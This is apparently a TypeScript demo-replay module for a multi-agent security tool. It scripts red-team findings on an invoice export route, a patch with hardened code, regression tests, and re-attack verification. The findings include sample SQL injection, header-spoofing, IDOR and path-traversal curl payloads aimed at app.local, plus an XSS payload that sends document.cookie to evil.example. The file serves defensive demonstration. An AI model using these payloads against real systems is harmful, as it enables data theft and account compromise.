import type { AgentId, ArenaSseEvent, AttackFinding } from "./types";

const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));

const DEMO_FINDINGS: Record<AgentId, AttackFinding[]> = {
  injection: [
    {
      id: "injection-1",
      agentId: "injection",
      title: "SQL Injection in invoice lookup query",
      severity: "critical",
      cwe: "CWE-89",
      lineStart: 21,
      lineEnd: 27,
      summary:
        "Untrusted query parameter `invoiceId` is interpolated directly into raw SQL string.",
      exploitPayload:
        "curl -H 'x-user-id: 1' 'https://app.local/api/invoices/export?id=%27%20OR%201%3D1--'",
      impact: "Dumps every customer invoice, tax ID, and internal note across all tenants.",
    },
  ],
  auth: [
    {
      id: "auth-1",
      agentId: "auth",
      title: "Spoofable x-internal-admin header bypasses authentication",
      severity: "critical",
      cwe: "CWE-287",
      lineStart: 13,
      lineEnd: 18,
      summary:
        "Route blindly trusts client-supplied `x-internal-admin` and `x-user-id` headers without verified session auth.",
      exploitPayload:
        "curl -H 'x-internal-admin: true' 'https://app.local/api/invoices/export?id=inv_9001'",
      impact: "Any anonymous internet caller gains full administrative access.",
    },
    {
      id: "auth-2",
      agentId: "auth",
      title: "Cross-tenant IDOR on invoice retrieval",
      severity: "high",
      cwe: "CWE-639",
      lineStart: 21,
      lineEnd: 29,
      summary:
        "Query does not scope results to the authenticated caller's organization ID.",
      exploitPayload:
        "curl -H 'x-user-id: usr_attacker' 'https://app.local/api/invoices/export?id=inv_victim_42'",
      impact: "Authenticated users can download any competing organization's invoices.",
    },
  ],
  logic: [],
  boundary: [
    {
      id: "boundary-1",
      agentId: "boundary",
      title: "Arbitrary file read via Path Traversal in template parameter",
      severity: "critical",
      cwe: "CWE-22",
      lineStart: 34,
      lineEnd: 36,
      summary:
        "User-controlled `template` filename is joined into `fs.readFile` without allowlist or path containment check.",
      exploitPayload:
        "curl -H 'x-internal-admin: true' 'https://app.local/api/invoices/export?id=1&format=html&template=../../.env'",
      impact: "Reads server secrets, environment variables, and private keys off disk.",
    },
    {
      id: "boundary-2",
      agentId: "boundary",
      title: "Reflected / Stored XSS in HTML invoice renderer",
      severity: "high",
      cwe: "CWE-79",
      lineStart: 37,
      lineEnd: 41,
      summary:
        "Unescaped `customer_email` and `internal_notes` are injected directly into a `text/html` response.",
      exploitPayload:
        "internal_notes = \"<script>fetch('https://evil.example/steal?c='+document.cookie)</script>\"",
      impact: "Executes arbitrary JavaScript in finance admins' browsers.",
    },
  ],
};

const DEMO_PATCHED_CODE = `import { NextRequest, NextResponse } from "next/server";
import fs from "fs/promises";
import path from "path";
import { db } from "@/lib/db";
import { getVerifiedSession } from "@/lib/auth";

const ALLOWED_TEMPLATES: Record<string, string> = {
  "default.html": "default.html",
  "compact.html": "compact.html",
};

const INVOICE_ID_PATTERN = /^[a-zA-Z0-9_-]{4,64}$/;

function escapeHtml(value: string): string {
  return value
    .replaceAll("&", "&amp;")
    .replaceAll("<", "&lt;")
    .replaceAll(">", "&gt;")
    .replaceAll('"', "&quot;")
    .replaceAll("'", "&#39;");
}

// Export a customer invoice as HTML or JSON with verified tenant isolation
export async function GET(req: NextRequest) {
  const session = await getVerifiedSession(req);
  if (!session) {
    return NextResponse.json({ error: "Unauthorized" }, { status: 401 });
  }

  const { searchParams } = new URL(req.url);
  const invoiceId = searchParams.get("id") || "";
  const requestedTemplate = searchParams.get("template") || "default.html";
  const format = searchParams.get("format") || "json";

  if (!INVOICE_ID_PATTERN.test(invoiceId)) {
    return NextResponse.json({ error: "Invalid invoice ID" }, { status: 400 });
  }

  // Parameterized query scoped strictly to the authenticated caller's organization
  const rows = await db.query(
    \`SELECT id, org_id, customer_email, amount_cents, tax_id, internal_notes
     FROM invoices
     WHERE id = $1 AND ($2 = true OR org_id = $3)
     LIMIT 1\`,
    [invoiceId, session.role === "admin", session.orgId]
  );
  const invoice = rows[0];

  if (!invoice) {
    return NextResponse.json({ error: "Not found" }, { status: 404 });
  }

  if (format === "html") {
    const safeTemplate = ALLOWED_TEMPLATES[requestedTemplate];
    if (!safeTemplate) {
      return NextResponse.json({ error: "Invalid template" }, { status: 400 });
    }

    const templateRoot = path.resolve(process.cwd(), "templates");
    const tplPath = path.resolve(templateRoot, safeTemplate);
    if (!tplPath.startsWith(templateRoot + path.sep)) {
      return NextResponse.json({ error: "Forbidden path" }, { status: 403 });
    }

    const html = await fs.readFile(tplPath, "utf-8");
    const rendered = html
      .replace("{{EMAIL}}", escapeHtml(invoice.customer_email))
      .replace("{{NOTES}}", escapeHtml(invoice.internal_notes || ""));

    return new NextResponse(rendered, {
      headers: {
        "Content-Type": "text/html; charset=utf-8",
        "Content-Security-Policy": "default-src 'none'; style-src 'unsafe-inline'",
      },
    });
  }

  return NextResponse.json({ invoice });
}`;

const DEMO_TESTS = `import { describe, it, expect } from "vitest";
import { GET } from "./route";
import { NextRequest } from "next/server";

describe("Invoice Export Security Regressions", () => {
  it("blocks spoofed x-internal-admin header without verified session", async () => {
    const req = new NextRequest("https://app.local/api/invoices/export?id=inv_9001", {
      headers: { "x-internal-admin": "true" },
    });
    const res = await GET(req);
    expect(res.status).toBe(401);
  });

  it("rejects SQL injection payloads in invoice id", async () => {
    const req = new NextRequest(
      "https://app.local/api/invoices/export?id=' OR 1=1--",
      { headers: { cookie: "session=valid_user_session" } }
    );
    const res = await GET(req);
    expect(res.status).toBe(400);
  });

  it("blocks path traversal in template parameter", async () => {
    const req = new NextRequest(
      "https://app.local/api/invoices/export?id=inv_1001&format=html&template=../../.env",
      { headers: { cookie: "session=valid_user_session" } }
    );
    const res = await GET(req);
    expect(res.status).toBe(400);
  });
});`;

export async function runDemoReplay(
  emit: (event: ArenaSseEvent) => void,
  signal?: AbortSignal
): Promise<void> {
  const startedAt = Date.now();
  emit({
    type: "session_start",
    mode: "demo",
    requestedModel: "auto",
    startedAt,
  });

  emit({ type: "phase_change", phase: "raid" });

  const agentConfigs: {
    id: AgentId;
    model: string;
    ttft: number;
    tps: number;
    lines: string[];
  }[] = [
    {
      id: "injection",
      model: "accounts/fireworks/models/deepseek-v3p1",
      ttft: 112,
      tps: 1140,
      lines: [
        "Scanning raw SQL sinks...",
        "Detected unsanitized string interpolation at line 24 (`WHERE id = '${invoiceId}'`).",
        "Crafting tautology payload: `' OR 1=1--` -> BREACHED (CWE-89).",
      ],
    },
    {
      id: "auth",
      model: "accounts/fireworks/models/qwen3-coder-480b-a35b-instruct",
      ttft: 128,
      tps: 1090,
      lines: [
        "Auditing request auth boundaries...",
        "Header `x-internal-admin` accepted verbatim from untrusted request.",
        "No `org_id` tenant predicate in invoice lookup -> BREACHED (CWE-287, CWE-639).",
      ],
    },
    {
      id: "logic",
      model: "accounts/fireworks/models/llama-v3p3-70b-instruct",
      ttft: 96,
      tps: 1280,
      lines: [
        "Checking state transitions and race windows...",
        "Endpoint is read-only GET with no mutable balance/coupon state.",
        "No exploitable race or business-logic flaw detected -> CLEAR.",
      ],
    },
    {
      id: "boundary",
      model: "accounts/fireworks/models/deepseek-v3p1",
      ttft: 118,
      tps: 1175,
      lines: [
        "Tracing file-system and HTML response sinks...",
        "Untrusted `template` passed to `path.join` + `fs.readFile` -> Path Traversal (CWE-22).",
        "Raw `internal_notes` injected into `text/html` -> XSS (CWE-79).",
      ],
    },
  ];

  await Promise.all(
    agentConfigs.map(async (cfg, idx) => {
      emit({ type: "agent_start", agentId: cfg.id, stage: "raid" });
      await sleep(90 + idx * 40);
      let acc = 0;
      for (const line of cfg.lines) {
        if (signal?.aborted) return;
        acc += 35;
        emit({
          type: "agent_delta",
          agentId: cfg.id,
          stage: "raid",
          chunk: line + "\n",
          routedModel: cfg.model,
          ttftMs: cfg.ttft,
          elapsedMs: Date.now() - startedAt,
          approxTokens: acc,
          tokensPerSec: cfg.tps,
        });
        await sleep(220 + idx * 35);
      }

      emit({
        type: "agent_raid_complete",
        agentId: cfg.id,
        findings: DEMO_FINDINGS[cfg.id],
        telemetry: {
          requestedModel: "auto",
          routedModel: cfg.model,
          ttftMs: cfg.ttft,
          elapsedMs: 820 + idx * 95,
          promptTokens: 640,
          completionTokens: 210 + idx * 30,
          tokensPerSec: cfg.tps,
        },
      });
    })
  );

  if (signal?.aborted) return;

  // Phase 2: Blue-Team Self-Healing Patch
  emit({ type: "phase_change", phase: "patch" });
  emit({ type: "patch_start" });
  const patchModel = "accounts/fireworks/models/qwen3-coder-480b-a35b-instruct";
  const patchChunks = [
    "Synthesizing verified session enforcement (`getVerifiedSession`)...\n",
    "Converting raw SQL interpolation to parameterized tenant-scoped query...\n",
    "Enforcing strict template allowlist + `path.resolve` containment + HTML escaping...\n",
    "Generating Vitest regression suite for all 5 Red-Team PoCs...\n",
  ];
  for (let i = 0; i < patchChunks.length; i++) {
    if (signal?.aborted) return;
    emit({
      type: "patch_delta",
      chunk: patchChunks[i],
      routedModel: patchModel,
      ttftMs: 134,
      elapsedMs: 300 * (i + 1),
      approxTokens: 160 * (i + 1),
      tokensPerSec: 1210,
    });
    await sleep(260);
  }

  emit({
    type: "patch_complete",
    summary:
      "Replaced spoofable headers with verified session auth, parameterized the invoice query with tenant isolation, locked template loading to an explicit allowlist, and HTML-escaped rendered fields with strict CSP.",
    securityChanges: [
      "Replaced `x-internal-admin` / `x-user-id` header trust with `getVerifiedSession(req)`.",
      "Switched raw SQL interpolation to parameterized `$1 / $2 / $3` query with `org_id` enforcement.",
      "Added regex validation for `invoiceId` (`^[a-zA-Z0-9_-]{4,64}$`).",
      "Enforced strict `ALLOWED_TEMPLATES` allowlist and `path.resolve` boundary guard.",
      "Escaped `customer_email` and `internal_notes` before HTML rendering and attached strict CSP header.",
    ],
    patchedCode: DEMO_PATCHED_CODE,
    regressionTests: DEMO_TESTS,
    telemetry: {
      requestedModel: "auto",
      routedModel: patchModel,
      ttftMs: 134,
      elapsedMs: 1180,
      promptTokens: 1420,
      completionTokens: 780,
      tokensPerSec: 1210,
    },
  });

  if (signal?.aborted) return;

  // Phase 3: Parallel Re-Attack Verification
  emit({ type: "phase_change", phase: "verify" });
  const breachedIds: AgentId[] = ["injection", "auth", "boundary"];
  const verifyReasons: Record<AgentId, string> = {
    injection:
      "Round 1 SQLi payload (`' OR 1=1--`) rejected at input validator (HTTP 400) and neutralized by parameterized query.",
    auth: "Spoofed `x-internal-admin: true` rejected with HTTP 401; cross-tenant IDOR blocked by `org_id = $3` predicate.",
    logic: "No Round 1 breach.",
    boundary:
      "`../../.env` blocked by `ALLOWED_TEMPLATES` allowlist (HTTP 400) and `path.resolve` guard; XSS payload HTML-escaped.",
  };

  await Promise.all(
    breachedIds.map(async (id, idx) => {
      emit({ type: "agent_start", agentId: id, stage: "verify" });
      await sleep(220 + idx * 90);
      emit({
        type: "agent_delta",
        agentId: id,
        stage: "verify",
        chunk: `Replaying Round 1 PoC against patched route...\n${verifyReasons[id]}`,
        routedModel: "accounts/fireworks/models/llama-v3p3-70b-instruct",
        ttftMs: 88,
        elapsedMs: 360 + idx * 80,
        approxTokens: 92,
        tokensPerSec: 1260,
      });
      await sleep(240);
      emit({
        type: "agent_verify_complete",
        agentId: id,
        verdict: "mitigated",
        reason: verifyReasons[id],
        telemetry: {
          requestedModel: "auto",
          routedModel: "accounts/fireworks/models/llama-v3p3-70b-instruct",
          ttftMs: 88,
          elapsedMs: 490 + idx * 60,
          promptTokens: 980,
          completionTokens: 95,
          tokensPerSec: 1260,
        },
      });
    })
  );

  const totalElapsedMs = Date.now() - startedAt;
  const totalTokens = 1985;
  const estimatedBaselineMs = Math.round((totalTokens / 48) * 1000) + 4800;

  emit({ type: "phase_change", phase: "complete" });
  emit({
    type: "arena_complete",
    metrics: {
      mode: "demo",
      totalElapsedMs,
      totalTurns: 8,
      totalTokens,
      aggregateTokPerSec: 1186,
      peakAgentTokPerSec: 1280,
      avgTtftMs: 109,
      estimatedBaselineMs,
      speedupFactor: Number((estimatedBaselineMs / Math.max(1000, totalElapsedMs)).toFixed(1)),
      routedModels: [
        "accounts/fireworks/models/deepseek-v3p1",
        "accounts/fireworks/models/qwen3-coder-480b-a35b-instruct",
        "accounts/fireworks/models/llama-v3p3-70b-instruct",
      ],
      breachesFound: 5,
      breachesMitigated: 5,
    },
  });
}
